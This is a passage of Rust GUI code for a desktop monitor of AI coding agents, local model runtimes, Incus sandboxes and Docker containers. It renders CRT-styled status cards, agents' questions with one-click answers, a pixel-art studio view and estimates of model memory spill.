        let ink = Tone::Card(square);

        let lit = if self.in_use(item) { self.lit() } else { 1.0 };
        let folded = self.folds.is_folded(item);
        let named = card_name(
            &item.name,
            square,
            column_width,
            lit,
            Some((folds::key(item), folded)),
            self.sprite_for(item)
                .map(|(kind, _)| (kind, self.mode, self.studio.style == studio::sim::StudioStyle::Clay3d)),
        );
        // A folded card shows only its sculpted clay header strip (dash, mascot, name, chevron).
        if folded {
            return crate::wall_clay::monitor_card(
                column![named],
                square,
                self.mode,
                Message::Open(Open::Thing(item.id.clone())),
            );
        }

        let accent = Tone::Fixed(crate::wall_clay::crt_accent(square));
        let crt_ink = Tone::Fixed(crate::wall_clay::CRT_INK);
        let crt_soft = Tone::Fixed(crate::wall_clay::CRT_SOFT);

        let status_line = look::status(
            cut(
                &format!("{}, {}", what(item), doing.words),
                look::fits(crt_room, look::SMALL),
            ),
            accent,
        );

        let max_lines = if even { 6 } else { 3 };
        let max_cols = ((crt_room / 8.2).floor() as usize).max(16);
        let raw_items = self.monitor_lines(item, &doing, max_lines);
        let packed = pack_crt_lines(&raw_items, max_cols, max_lines);

        let mut body_lines = Column::new().spacing(0);
        for (idx, (text, is_code)) in packed.into_iter().enumerate() {
            let tone = if idx == 0 { crt_ink } else { crt_soft };
            body_lines = body_lines.push(if is_code {
                look::crt_ordered(text, tone)
            } else {
                look::crt_text(text, tone)
            });
        }

        let body_clip_h = max_lines as f32 * look::CRT_LINE;
        let screen = column![
            status_line,
            container(body_lines)
                .width(Fill)
                .height(Length::Fixed(body_clip_h))
                .clip(true),
        ]
        .spacing(look::S4);

        let cctv = matches!(square, Square::AtWork | Square::Asks);
        let crt_h = if even {
            Some(crate::wall_clay::CRT_HEIGHT)
        } else {
            Some(crate::wall_clay::CRT_HEIGHT_COMPACT)
        };
        let crt = crate::wall_clay::crt_viewport(screen, square, self.mode, cctv, crt_h);
        let mut uses = if item.running { numbers(item, true) } else { Vec::new() };
        if self.unseen.contains(&item.id) {
            uses.push("new".to_owned());
        }
        let plates_room: f32 = uses
            .iter()
            .map(|n| look::takes(n.chars().count(), look::SMALL) + 2.0 * look::PLATE_PAD[1] + look::S8)
            .sum();
        let strip_room = (column_width - 2.0 * crate::wall_clay::CLAY_PAD_H).max(100.0);
        let who_room = (strip_room - plates_room - look::S8).max(56.0);

        let mut body = column![named, crt].spacing(look::S8);
        if item.running || !uses.is_empty() || even {
            let mut strip = Row::new().spacing(look::S8).align_y(Center);
            if item.running {
                strip = strip.push(fact(cut(&who(item), look::fits(who_room, look::SMALL)), ink));
            }
            strip = strip.push(space().width(Fill));
            if !uses.is_empty() {
                strip = strip.push(plates_inline(uses, square));
            } else if even && !item.running {
                strip = strip.push(space().height(PLATES));
            }
            body = body.push(container(strip).height(PLATES).align_y(Center));
        }

        if item.running {
            let spills: Vec<Spill> = match &item.detail {
                Detail::Model { runtime, loaded, .. } => loaded
                    .iter()
                    .filter_map(|model| self.accepted.spill(runtime, model))
                    .collect(),
                _ => Vec::new(),
            };
            let most = |warns: bool| {
                let of_a_kind = spills.iter().filter(|spill| spill.warns() == warns);
                of_a_kind.max_by_key(|spill| spill.percent())
            };
            if let Some(spill) = most(true) {
                body = body.push(warned(spill.brief()));
            }
            if let Some(spill) = most(false) {
                body = body.push(plates_inline(vec![spill.brief()], square));
            }
        }

        crate::wall_clay::monitor_card(body, square, self.mode, Message::Open(Open::Thing(item.id.clone())))
    }

    /// What `item` is doing, as the colour of its card.
    fn square(&self, item: &Item, doing: &Doing) -> Square {
        let is_open = self.open_thing().is_some_and(|open| open.id == item.id);
        match &item.detail {
            _ if is_open => Square::Open,
            Detail::Agent { asks, .. } | Detail::Incus { asks, .. } if !asks.is_empty() => Square::Asks,
            Detail::Agent {
                worker: Some(worker), ..
            } if !item.running && worker.ended.is_some() => Square::Ended,
            _ if !item.running => Square::Stopped,
            _ if doing.at_work => Square::AtWork,
            // An agent that is not at work has finished, and it is the person's turn.
            _ if item.knows_waiting() => Square::Waits,
            _ => Square::Runs,
        }
    }

    fn doing(&self, item: &Item) -> Doing {
        let quiet = |words: String, note| Doing {
            words,
            at_work: false,
            note,
        };
        let waited = |since: u64| look::span(self.now_secs().saturating_sub(since));
        match &item.detail {
            Detail::Agent { asks, .. } | Detail::Incus { asks, .. } if !asks.is_empty() => quiet(
                format!("asks you something, {}", waited(asks[0].at)),
                Some((self.headline(item, &asks[0]), false)),
            ),
            Detail::Agent {
                worker: Some(worker), ..
            } if !item.running => quiet("ended".to_owned(), worker.ended.clone().map(|why| (why, false))),
            Detail::Agent { last_deed, .. } if item.active => Doing {
                words: item.now.clone(),
                at_work: true,
                note: last_deed.as_ref().map(|deed| (look::short_path(deed), true)),
            },
            Detail::Agent {
                worker: Some(worker), ..
            } => quiet(
                match item.since {
                    Some(since) => format!("waiting for you, {}", waited(since)),
                    None => item.now.clone(),
                },
                worker
                    .said
                    .as_ref()
                    .and_then(|said| said.lines().map(prose::plain).find(|line| !line.is_empty()))
                    .map(|line| (line, false)),
            ),
            Detail::Agent { .. } if item.knows_waiting() => match item.since {
                Some(since) => quiet(format!("waiting for you, {}", waited(since)), None),
                None => quiet(item.now.clone(), None),
            },
            Detail::Incus { task, .. } => {
                let task = task.as_ref().map(|task| (task.clone(), false));
                // A sandbox that does not run says so before its time left, which runs on.
                let resting = match item.now.as_str() {
                    _ if item.running => "",
                    "frozen" => "paused, ",
                    _ => "stopped, ",
                };
                match (self.command_in(item), self.seconds_left(item)) {
                    (Some(action), _) => Doing {
                        words: format!("running a command, {}", ending(action, self.now).0),
                        at_work: true,
                        note: Some((action.what.clone(), true)),
                    },
                    (None, Some(0)) => quiet("being deleted".to_owned(), task),
                    (None, Some(left)) if left <= LAST_STRETCH => {
                        quiet(format!("{resting}{}:{:02} left", left / 60, left % 60), task)
                    }
                    // To the nearest minute, as its Time left field and the change question say it.
                    (None, Some(left)) => quiet(format!("{resting}{} min left", (left + 30) / 60), task),
                    // A machine that is no sandbox has no time left; it is at work while its
                    // processors are busy. (The lookout never marks a sandbox active.)
                    (None, None) => Doing {
                        words: item.now.clone(),
                        at_work: item.active,
                        note: task,
                    },
                }
            }
            Detail::Docker { .. } => Doing {
                words: item.now.to_lowercase(),
                at_work: item.active,
                note: None,
            },
            Detail::Agent { .. } | Detail::Model { .. } => Doing {
                words: item.now.clone(),
                at_work: item.active,
                note: None,
            },
        }
    }

    // ---- the view of one thing -------------------------------------------------------------

    /// Picks the Heron Studio pixel mascot matching `item` (agents by model/harness, local model
    /// runtimes as the white llama; containers and VMs use none).
    fn sprite_for(&self, item: &Item) -> Option<(studio::sprites::SpriteKind, studio::sprites::Pose)> {
        use studio::sprites::{Pose, SpriteKind};
        match &item.detail {
            Detail::Agent {
                harness, worker, asks, ..
            } => {
                let model = self
                    .session_of(item)
                    .and_then(|(_, words)| words.model.as_deref())
                    .or_else(|| worker.as_ref().and_then(|w| w.model.as_deref()));
                let pose = if !asks.is_empty() {
                    Pose::Asking
                } else if item.active {
                    Pose::Working
                } else {
                    Pose::Waiting
                };
                Some((SpriteKind::for_agent(harness, model), pose))
            }
            Detail::Model { .. } => {
                let pose = if item.active { Pose::Working } else { Pose::Waiting };
                Some((SpriteKind::Local, pose))
            }
            Detail::Docker { .. } | Detail::Incus { .. } => None,
        }
    }

    /// Synchronizes Studio's desk actors and the readout's typewriter text with the current
    /// wall & sessions. The readout types out what the agent the camera is kept on does and
    /// thinks, and only while nobody asks: a question stands on the readout instead, whole.
    fn sync_studio(&mut self) {
        let items: Vec<Item> = self.things().to_vec();
        self.studio.sync(&items);
        let seated = |id: &str| items.iter().find(|item| item.id == id);
        let anyone_asks = self
            .studio
            .actors
            .iter()
            .filter_map(|actor| seated(&actor.item_id))
            .any(|item| studio::sim::Activity::of(item) == studio::sim::Activity::Asking);
        match self.studio.locked.as_deref().and_then(seated) {
            Some(item) if !anyone_asks => {
                let words = self.session_of(item).map(|(_, w)| w);
                let (key, text) = studio::dialogue_for(item, studio::sim::Activity::of(item), words);
                self.studio.set_dialogue(&key, &text);
            }
            _ => self.studio.clear_dialogue(),
        }
    }

    fn studio_act(&mut self, act: studio::Act) {
        match act {
            studio::Act::Step => {
                let items = self.sight.as_ref().map_or(&[][..], |sight| &sight.items);
                self.studio.step(items);
                self.sync_studio();
            }
            studio::Act::Frame => {
                let items = self.sight.as_ref().map_or(&[][..], |sight| &sight.items);
                if self.studio.frame(items) {
                    self.sync_studio();
                }
            }
            studio::Act::Type => {
                self.studio.step_typewriter();
            }
            studio::Act::Lock(id) => {
                let kept = self.studio.locked.as_deref() == Some(id.as_str());
                let items = self.sight.as_ref().map_or(&[][..], |sight| &sight.items);
                self.studio.keep_on((!kept).then_some(id), items);
                self.sync_studio();
            }
            studio::Act::Unlock => {
                self.studio.locked = None;
                self.sync_studio();
            }
            studio::Act::ToggleView => self.studio.expanded = !self.studio.expanded,
            studio::Act::CycleFocus => {
                let items: Vec<Item> = self.things().to_vec();
                self.studio.cycle_focus(&items);
                self.sync_studio();
            }
            studio::Act::Tracking(mode) => self.studio.set_tracking(mode),
            studio::Act::Style(style) => self.studio.set_style(style),
            studio::Act::ToggleYoloProps => self.studio.toggle_yolo_props(),
            studio::Act::ToggleScanlines => self.studio.toggle_scanlines(),
            studio::Act::SetSky(phase) => {
                self.day_night.studio_sky_auto = false;
                self.day_night.studio_manual = phase;
                self.persist_day_night();
            }
        }
    }

    /// Current local minutes since midnight (`0..1440`), honouring any `HERON_STUDIO_TIME` override.
    pub(super) fn current_minutes(&self) -> u16 {
        self.time_override.unwrap_or_else(|| (self.clock_minutes)(self.now))
    }

    /// Smooth Day -> Sunset -> Dusk -> Night lighting blend for Heron Studio right now.
    fn studio_solar(&self) -> crate::settings::SolarBlend {
        self.day_night.studio_solar(self.current_minutes())
    }

    fn persist_look(&self) {
        if self.save_look
            && let Err(error) = self.mode.save()
        {
            eprintln!("heron: could not remember the mode: {error}");
        }
    }

    fn persist_day_night(&self) {
        if let Err(error) = self.day_night.save() {
            eprintln!("heron: could not remember settings: {error}");
        }
    }

    fn probe_desktop_mode(&self) -> Task<Message> {
        Task::perform(background(self.desktop_probe), Message::DesktopMode)
    }

    fn apply_day_night(&mut self) {
        if self.day_night.window_sync {
            self.mode = self
                .day_night
                .synced_window_mode(self.current_minutes(), self.desktop_last, self.mode);
        }
    }

    fn settings_act(&mut self, act: crate::settings::Act) -> Task<Message> {
        use crate::settings::{Act, SyncSource};
        let mut probe_desktop = false;
        match act {
            Act::ToggleWindowSync => {
                let next = !self.day_night.window_sync;
                return self.settings_act(Act::SetWindowSync(next));
            }
            Act::SetWindowSync(on) => {
                self.day_night.window_sync = on;
                if on {
                    self.apply_day_night();
                    probe_desktop = self.day_night.source == SyncSource::Desktop;
                }
            }
            Act::SetWindowSource(source) => {
                self.day_night.source = source;
                self.day_night.window_sync = true;
                self.apply_day_night();
                probe_desktop = source == SyncSource::Desktop;
            }
            Act::ToggleStudioSky => {
                let next = !self.day_night.studio_sky_auto;
                return self.settings_act(Act::SetStudioSkyAuto(next));
            }
            Act::SetStudioSkyAuto(on) => {
                if !on && self.day_night.studio_sky_auto {
                    self.day_night.studio_manual = self.studio_solar().nearest_phase();
                }
                self.day_night.studio_sky_auto = on;
            }
            Act::SetStudioSkyManual(phase) => {
                self.day_night.studio_sky_auto = false;
                self.day_night.studio_manual = phase;
            }
            Act::StepDay(delta) => {
                self.day_night.step_day(delta);
                self.apply_day_night();
            }
            Act::StepNight(delta) => {
                self.day_night.step_night(delta);
                self.apply_day_night();
            }
        }
        self.persist_day_night();
        if probe_desktop {
            self.probe_desktop_mode()
        } else {
            Task::none()
        }
    }

    fn studio_page(&self, size: Size) -> Element<'_, Message> {
        studio::view(
            &self.studio,
            self.studio_solar(),
            self.day_night.studio_sky_auto,
            self.things(),
            &self.seen,
            self.icon.clone(),
            |item, ask| self.studio_question(item, ask),
            size,
        )
    }

    /// What Studio's readout shows of a question an agent at a desk waits on: its words, and
    /// the answers one click gives. A yes or no is such, and a pick of a few short answers;
    /// whatever takes more, and whatever is answered in a terminal, is answered in the agent's
    /// view, which the readout leads to.
    fn studio_question(&self, item: &Item, ask: &Ask) -> studio::Question {
        /// The most answers, and the most letters in all of them, that fit beside the question.
        const FEW: usize = 3;
        const SHORT: usize = 30;
        let key = ask_key(item, ask);
        let sent = self.sent.contains(&key);
        let answer = |words: &str, pairs: Value| {
            let reply = pairs.as_object().cloned();
            (
                words.to_owned(),
                Message::Answer {
                    key: key.clone(),
                    reply,
                },
            )
        };
        // The readout is given all of the question, every line of it: it offers an answer
        // only while it can show all of that.
        let (headline, detail, answers) = match &ask.prompt {
            Prompt::Confirm { title, message } => (
                title.clone(),
                Some(message.as_str()),
                vec![
                    answer("Yes", json!({ "confirmed": true })),
                    answer("No", json!({ "confirmed": false })),
                ],
            ),
            Prompt::Pick { title, options }
                if options.len() <= FEW
                    && options.iter().map(|option| option.chars().count()).sum::<usize>() <= SHORT =>
            {
                (
                    title.clone(),
                    None,
                    options
                        .iter()
                        .map(|option| answer(option, json!({ "value": option })))
                        .collect(),
                )
            }
            _ => (self.headline(item, ask), None, Vec::new()),
        };
        studio::Question {
            headline,
            detail: detail.map(str::to_owned),
            answers: if ask.id.is_some() && !sent { answers } else { Vec::new() },
            note: sent.then_some("Your answer is on its way."),
        }
    }

    /// Centered 70s/80s/90s 3D-clay CRT security-monitor modal opened when clicking any card on
    /// the wall (or Settings / Give an agent a task). Replaces the old flat blue side sheet.
    fn monitor_modal<'a>(&'a self, open: &'a Open, window: Size) -> Element<'a, Message> {
        let modal_w = (window.width - 2.0 * look::S32).clamp(480.0, 780.0);
        let modal_h = (window.height - 2.0 * look::S16).max(420.0);
        // Inner readable width inside the 9-slice clay housing (36 px) + CRT screen well (48 px) + scrollbar.
        let room = (modal_w - 84.0 - look::SCROLLBAR_ROOM).max(320.0);
        let (heading, portrait, square, active, channel_tag, body) = match open {
            Open::History => return self.history(window.width),
            Open::Studio => return self.studio_page(window),
            Open::Changes(item_id) => return self.changes_view(item_id, window.width),
            Open::NewTask => (
                NEW_TASK.to_owned(),
                None,
                Square::Open,
                false,
                "CH-TASK // DISPATCH CONSOLE".to_owned(),
                self.new_task(),
            ),
            Open::Settings => (
                SETTINGS.to_owned(),
                None,
                Square::Open,
                false,
                "CH-SYS // MONITOR CALIBRATION".to_owned(),
                self.settings_view(),
            ),
            Open::Thing(key) => match self.find(key) {
                Some(item) => {
                    let doing = self.doing(item);
                    let sq = self.status_square(item, &doing);
                    let live = self.in_use(item) || sq == Square::Asks;
                    let ch = match &item.detail {
                        Detail::Agent { harness, .. } => {
                            format!("CAM {} // {}", item.started_by.to_uppercase(), harness.to_uppercase())
                        }
                        Detail::Model { runtime, .. } => format!("CH-GPU // {}", runtime.to_uppercase()),
                        Detail::Incus { .. } => "CH-VM // INCUS MONITOR".to_owned(),
                        Detail::Docker { .. } => "CH-BOX // DOCKER MONITOR".to_owned(),
                    };
                    (
                        item.name.clone(),
                        self.sprite_for(item),
                        sq,
                        live,
                        ch,
                        self.about(item, room),
                    )
                }
                None if self.starting.as_ref() == Some(key) => {
                    let mut starting = column![fact("It is starting.", ON_VIEW_SOFT)].spacing(look::S8);
                    if let Some(words) = said(&self.outcome, key) {
                        starting = starting.push(fact(words, ON_VIEW).wrapping(Wrapping::WordOrGlyph));
                    }
                    (
                        "A new agent".to_owned(),
                        None,
                        Square::AtWork,
                        true,
                        "CH-INIT // BOOTING".to_owned(),
                        starting.into(),
                    )
                }
                None => match &self.vanished {
                    Some((id, name)) => (
                        name.clone(),
                        None,
                        Square::Stopped,
                        false,
                        "CH-LOG // OFFLINE".to_owned(),
                        self.gone(id, name, room),
                    ),
                    None => (
                        sight::docker_name(key).unwrap_or(key).to_owned(),
                        None,
                        Square::Stopped,
                        false,
                        "CH-LOG // OFFLINE".to_owned(),
                        self.gone(key, key, room),
                    ),
                },
            },
        };

        let chassis_ink = Tone::Card(square);
        let mut head = Row::new().spacing(BETWEEN).align_y(Center);
        if let Some((kind, _)) = portrait {
            head = head.push(view_portrait(
                kind,
                self.mode,
                self.studio.style == studio::sim::StudioStyle::Clay3d,
            ));
        }
        let close_btn = button(look::label("Close"))
            .padding([look::S4, look::S12])
            .style(look::clay_modal_close(square))
            .on_press(Message::Close);

        let head = head
            .push(title(heading, chassis_ink).wrapping(Wrapping::WordOrGlyph).width(Fill))
            .push(close_btn);

        let crt_accent = Tone::Fixed(crate::wall_clay::crt_accent(square));
        let rec_badge = if active { "● LIVE FEED" } else { "○ STANDBY" };
        let crt_hud = row![
            look::status(channel_tag, crt_accent),
            space().width(Fill),
            look::typed(rec_badge, crt_accent),
        ]
        .align_y(Center);

        let screen_body = scrollable(column![crt_hud, space().height(look::S8), body].width(Fill))
            .direction(look::scrollbar())
            .width(Fill)
            .height(Fill)
            .style(look::scroll(ON_VIEW_SOFT));
        let model_plate = look::maker("HERON PVM-90 // CRT MONITOR", chassis_ink);

        crate::wall_clay::monitor_modal(
            head,
            screen_body,
            model_plate,
            square,
            self.mode,
            active,
            Size::new(modal_w, modal_h),
        )
    }

    /// True status colour of `item` regardless of whether it is currently open (used to tint the
    /// modal CRT monitor chassis so an active agent opens as a green CRT, waiting as pink, etc.).
    fn status_square(&self, item: &Item, doing: &Doing) -> Square {
        match &item.detail {
            Detail::Agent { asks, .. } | Detail::Incus { asks, .. } if !asks.is_empty() => Square::Asks,
            Detail::Agent {
                worker: Some(worker), ..
            } if !item.running && worker.ended.is_some() => Square::Ended,
            _ if !item.running => Square::Stopped,
            _ if doing.at_work => Square::AtWork,
            _ if item.knows_waiting() => Square::Waits,
            _ => Square::Runs,
        }
    }

    /// The screen picture to show for `item`, only while `item` is a running VM matching the
    /// cached `(project, name)` key.
    fn shown_screen(&self, item: &Item) -> Option<&image::Handle> {
        if !item.running || item.isolation != Isolation::Vm {
            return None;
        }
        let Detail::Incus { project, .. } = &item.detail else {
            return None;
        };
        let ((p, n), screen) = self.screen.as_ref()?;
        (p == project && n == &item.name).then_some(screen)
    }

    /// The view of one thing: its facts in a hollow, what can be done to it, then each part of
    /// what is known about it under its name, in a hollow of its own.
    fn about<'a>(&'a self, item: &'a Item, room: f32) -> Element<'a, Message> {
        let mut page = Column::new();
        if let Some(screen) = self.shown_screen(item) {
            let screen = image(screen.clone()).width(Fill).border_radius(look::ROUND_BUTTON);
            page = page.push(screen).push(space().height(look::S16));
        }
        let session = self.session_of(item);
        page = page.push(self.facts(item, session.map(|(_, words)| words), room));
        // What a part holds has the hollow's padding less room than the view.
        let inside = room - 2.0 * look::HOLLOW_PAD[1];
        match &item.detail {
            Detail::Agent {
                pane,
                helpers,
                asks,
                worker,
                ..
            } => {
                // What comes and goes above the field to tell it something stands in a column of
                // its own: Iced keeps a widget's state, its focus too, by its place among its
                // siblings, and the field must keep its place.
                let mut above = self.actions(Column::new(), item);
                for ask in asks {
                    above = self.asked(above, item, ask, *pane);
                }
                if let Some(worker) = worker {
                    above = above.push(part("Its task", prose::view(&worker.task, Message::Visit)));
                }
                let said = session
                    .and_then(|(_, words)| words.said.as_deref())
                    .or(worker.as_ref().and_then(|worker| worker.said.as_deref()));
                if let Some(said) = said {
                    above = above.push(part("What it said last", prose::view(said, Message::Visit)));
                }
                page = page.push(above);
                if let Some(worker) = worker {
                    if let Some(why) = &worker.ended {
                        page = page.push(part(
                            "Why it ended",
                            fact(why.as_str(), ON_VIEW).wrapping(Wrapping::WordOrGlyph),
                        ));
                    }
                    if item.running {
                        let id = worker.id.clone();
                        let saying = self.sayings.get(&id).map_or("", String::as_str);
                        page = page.push(heading("Tell it something")).push(
                            text_input("What it should know, or do next", saying)
                                .id(saying_id(&id))
                                .on_input({
                                    let id = id.clone();
                                    move |text| Message::Saying(id.clone(), text)
                                })
                                .on_submit(Message::Say(id.clone()))
                                .padding(FIELD_PAD)
                                .size(look::SMALL)
                                .style(look::field),
                        );
                        page = page
                            .push(space().height(look::S8))
                            .push(press("Send", Press::Plain, Message::Say(id)));
                        if item.active {
                            page = page.push(fact("It takes it in at its next step.", ON_VIEW_SOFT));
                        }
                    }
                }
                page = self.tell_in_tern(page, item);
                let deeds = session.map(|(deeds, _)| deeds).filter(|deeds| !deeds.is_empty());
                page = page.push(match deeds {
                    Some(deeds) => part("What it did last", self.deeds(deeds, inside)),
                    None => column![
                        heading("What it did last"),
                        fact("Nothing that is written down.", ON_VIEW_SOFT)
                    ]
                    .into(),
                });
                // The whole of what it did, in History: yellow words, since they lead to a view.
                if let Detail::Agent {
                    harness,
                    session_file: Some(file),
                    ..
                } = &item.detail
                    && let Some(harness) = past::Harness::from_agent_harness(harness)
                {
                    let whole = history_view::Act::Whole(harness, file.into());
                    page = page
                        .push(space().height(look::S8))
                        .push(link("Whole session", Message::Past(whole)));
                }
                page = self.changes_part(page, item, inside);
                if !helpers.is_empty() {
                    let mut under = Column::new().spacing(look::S4);
                    for helper in helpers {
                        let command = cut(&look::short_path(&helper.command), look::fits_typed(inside - 40.0));
                        under = under.push(row![
                            container(typed(command, ON_VIEW)).width(Fill).clip(true),
                            link(
                                "end",
                                Message::End {
                                    item: item.id.clone(),
                                    ending: helper.ending.clone(),
                                }
                            ),
                        ]);
                        if let Some(asking) = self.asks_to_end(item, &helper.ending) {
                            under = under.push(asking);
                        }
                    }
                    page = page.push(part("Running under it", under));
                }
                let made: Vec<&Item> = self
                    .things()
                    .iter()
                    .filter(|other| other.owner.as_deref() == Some(&item.id))
                    .collect();
                if !made.is_empty() {
                    page = page.push(heading("What it started"));
                    for other in made {
                        page = page.push(self.link_to(other, room));
                    }
                }
            }
            Detail::Model { runtime, pid, loaded } => {
                page = self.actions(page, item);
                page = self.runtime_models(page, item, runtime, *pid, loaded, inside);
                page = page.push(heading("Graphics cards"));
                match self.seen.get(&Want::Cards) {
                    Some(Seen::Cards(cards)) => {
                        let mut shown = Column::new().spacing(look::S8);
                        for (number, card) in cards.iter().enumerate() {
                            let lines = column![
                                fact(format!("{} (card {number})", card.name), ON_VIEW),
                                fact(
                                    format!(
                                        "{} of {} in use, {}% busy",
                                        look::memory(card.used_mib),
                                        look::memory(card.total_mib),
                                        card.busy_percent
                                    ),
                                    ON_VIEW_SOFT,
                                ),
                            ];
                            shown = shown.push(look::sunk(faring(lines, &card.health), Square::Open));
                        }
                        page = page.push(shown);
                    }
                    Some(Seen::Nothing(why)) => {
                        page = page.push(fact(why.clone(), ON_VIEW_SOFT).wrapping(Wrapping::WordOrGlyph))
                    }
                    _ => {}
                }
                page = self.could_load(page, runtime, *pid, inside);
            }
            Detail::Incus { project, asks, .. } => {
                // What it asks comes first.
                for ask in asks {
                    page = self.asked(page, item, ask, None);
                }
                page = self.limits_part(page, item);
                page = self.actions(page, item);
                page = self.ports_part(page, item, room);
                page = self.snapshots_part(page, item, room);
                page = self.files_part(page, item, room);
                page = self.story(page, &item.name, room);
                let console = Want::Console {
                    project: project.clone(),
                    name: item.name.clone(),
                };
                page = self.printed(page, "On its console", self.seen.get(&console));
            }
            Detail::Docker { .. } => {
                page = self.limits_part(page, item);
                page = self.actions(page, item);
                let log = Want::DockerLog {
                    name: item.name.clone(),
                };
                page = self.printed(page, "What it printed last", self.seen.get(&log));
            }
        }
        page.into()
    }

    /// What a model runtime said to its view, while it is open: what it holds and has, or why
    /// it could not be asked. `None` before it has answered, and for a program the window knows
    /// no questions for.
    fn runtime_said(&self, runtime: &str, pid: u32) -> Option<&Seen> {
        let runtime = crate::sources::runtimes::Runtime::of(runtime)?;
        self.seen.get(&Want::Runtime { runtime, pid })
    }

    /// The models a model runtime holds in memory, each in a hollow: its name, where it sits,
    /// what is to be said and done when part of it spilled into the PC's memory (`spill_lines`),
    /// how much it reads at once and how long it is kept, how busy and how fast the runtime is
    /// with it. What the runtime said to its view is fresher and says more than what the wall
    /// has, `loaded`; until it has answered, the wall's stands.
    fn runtime_models<'a>(
        &'a self,
        mut page: Column<'a, Message>,
        item: &'a Item,
        runtime: &'a str,
        pid: u32,
        loaded: &'a [Loaded],
        inside: f32,
    ) -> Column<'a, Message> {
        let (loaded, others, why) = match self.runtime_said(runtime, pid) {
            Some(Seen::Runtime(report)) => (report.loaded.as_slice(), report.others.as_slice(), None),
            Some(Seen::Nothing(why)) => (loaded, &[][..], Some(why.as_str())),
            _ => (loaded, &[][..], None),
        };
        page = page.push(heading("Models in memory"));
        if loaded.is_empty() {
            let none = why.unwrap_or("None that it tells about.").to_owned();
            page = page.push(fact(none, ON_VIEW_SOFT).wrapping(Wrapping::WordOrGlyph));
        }
        // Ollama lets go of a model when asked; the window knows of no other runtime that does.
        let unloads = runtime == "ollama";
        let button_room = look::takes(UNLOAD.len(), look::SMALL) + 2.0 * BUTTON_PAD + BETWEEN;
        let name_room = if unloads { inside - button_room } else { inside };
        let mut models = Column::new().spacing(look::S8);
        for model in loaded {
            let named = container(name(cut(&model.name, look::fits(name_room, look::BODY)), ON_VIEW))
                .width(Fill)
                .clip(true);
            let top: Element<'a, Message> = match unloads {
                true => row![
                    named,
                    press(
                        UNLOAD,
                        Press::Plain,
                        Message::Unload {
                            item: item.id.clone(),
                            model: model.name.clone(),
                        }
                    )
                ]
                .spacing(BETWEEN)
                .align_y(Center)
                .into(),
                false => named.into(),
            };
            let mut lines = column![top];
            if let Some(place) = model.place() {
                lines = lines.push(fact(place, ON_VIEW_SOFT).wrapping(Wrapping::WordOrGlyph));
            }
            if let Some(spill) = self.accepted.spill(runtime, model) {
                lines = self.spill_lines(lines, item, runtime, model, spill, others);
            }
            let reads = (model.context > 0).then(|| format!("reads {} tokens at once", model.context));
            let kept = model
                .unloads_at
                .map(|at| format!("kept for {}", look::span(at.saturating_sub(self.now_secs()))));
            let reading: Vec<String> = reads.into_iter().chain(kept).collect();
            if !reading.is_empty() {
                lines = lines.push(fact(reading.join(", "), ON_VIEW_SOFT));
            }
            for words in model.speed.words() {
                lines = lines.push(fact(words, ON_VIEW_SOFT).wrapping(Wrapping::WordOrGlyph));
            }
            models = models.push(look::sunk(lines, Square::Open));
        }
        page.push(models)
    }

    /// Under a model part of which lies in the PC's memory. First that, on a yellow plate, or
    /// as a plain fact once the user accepted it. Then what would move it onto a graphics card,
    /// only where that would work: Ollama loads it again when it would fit there now; when it
    /// would not, the view says what holds each card, and for llama.cpp that it was started so.
    /// Then its buttons: "Load it again" where that helps, and "Accept it" or "Warn again".
    fn spill_lines<'a>(
        &self,
        mut lines: Column<'a, Message>,
        item: &Item,
        runtime: &str,
        model: &Loaded,
        spill: Spill,
        others: &[Other],
    ) -> Column<'a, Message> {
        let soft = |words: String| fact(words, ON_VIEW_SOFT).wrapping(Wrapping::WordOrGlyph);
        lines = lines.push(match spill.warns() {
            true => warned(spill.words()),
            false => soft(spill.words()).into(),
        });
        let meters = self.sight.as_ref().map_or(&[][..], |sight| sight.meters.as_slice());
        let mut deeds = Row::new().spacing(BETWEEN);
        match cure(runtime, model, meters, others) {
            Cure::Reload(cards) => {
                lines = lines.push(soft(format!("It would fit on {cards} now.")));
                deeds = deeds.push(press(
                    RELOAD,
                    Press::Plain,
                    Message::Reload {
                        item: item.id.clone(),
                        model: model.name.clone(),
                        context: model.context,
                        unloads_at: model.unloads_at,
                    },
                ));
            }
            // What is accepted is left in peace: why it stays there is said while it warns.
            Cure::Full(why) if spill.warns() => lines = lines.extend(why.into_iter().map(|words| soft(words).into())),
            Cure::Started if spill.warns() => lines = lines.push(soft(STARTED_SO.to_owned())),
            Cure::Full(_) | Cure::Started | Cure::Unknown => {}
        }
        let (runtime, model) = (runtime.to_owned(), model.name.clone());
        deeds = deeds.push(match spill {
            Spill::Accepted { .. } => press(WARN_AGAIN, Press::Plain, Message::WarnAgain { runtime, model }),
            Spill::Warns { percent } | Spill::Worse { percent, .. } => press(
                ACCEPT,
                Press::Plain,
                Message::Accept {
                    runtime,
                    model,
                    percent,
                },
            ),
        });
        lines.push(container(deeds).padding(Padding::ZERO.top(look::S8).bottom(look::S4)))
    }

    /// The models a runtime has and does not hold, under a note that what each needs is an
    /// estimate: each with the size of its file and whether it would fit on the graphics cards,
    /// or in the PC's memory, as they are free now. Nothing while the runtime has told of none.
    fn could_load<'a>(&self, page: Column<'a, Message>, runtime: &str, pid: u32, inside: f32) -> Column<'a, Message> {
        let Some(Seen::Runtime(report)) = self.runtime_said(runtime, pid) else {
            return page;
        };
        if report.installed.is_empty() {
            return page;
        }
        let meters = self.sight.as_ref().map_or(&[][..], |sight| sight.meters.as_slice());
        let cards: Vec<(u32, u64)> = meters
            .iter()
            .filter_map(|meter| match meter.gauge {
                Gauge::Card(index) => Some((index, meter.free_mib)),
                Gauge::Ram => None,
            })
            .collect();
        let ram = meters
            .iter()
            .find(|meter| meter.gauge == Gauge::Ram)
            .map(|meter| meter.free_mib);
        let why = format!(
            "What each needs is an estimate: its file and a fifth more, for what it keeps of what it reads (its KV \
             cache) and room to work. A card has room for it only beside the {} llama.cpp leaves free.",
            look::memory(model::CARD_MARGIN)
        );
        let size_room = look::takes("99.9 GB".len(), look::SMALL) + BETWEEN;
        let mut list = column![fact(why, ON_VIEW_SOFT).wrapping(Wrapping::WordOrGlyph)].spacing(look::S8);
        for model in &report.installed {
            let named = container(fact(
                cut(&model.name, look::fits(inside - size_room, look::SMALL)),
                ON_VIEW,
            ))
            .width(Fill)
            .clip(true);
            let size = fact(model.mib.map(look::memory).unwrap_or_default(), ON_VIEW_SOFT);
            let verdict = match model.mib {
                Some(mib) => model::fit(mib, &cards, ram),
                None => "its size is not told, so whether it fits is not known".to_owned(),
            };
            list = list.push(column![
                row![named, size].spacing(BETWEEN),
                fact(verdict, ON_VIEW_SOFT).wrapping(Wrapping::WordOrGlyph)
            ]);
        }
        page.push(part("Could be loaded", list))
    }
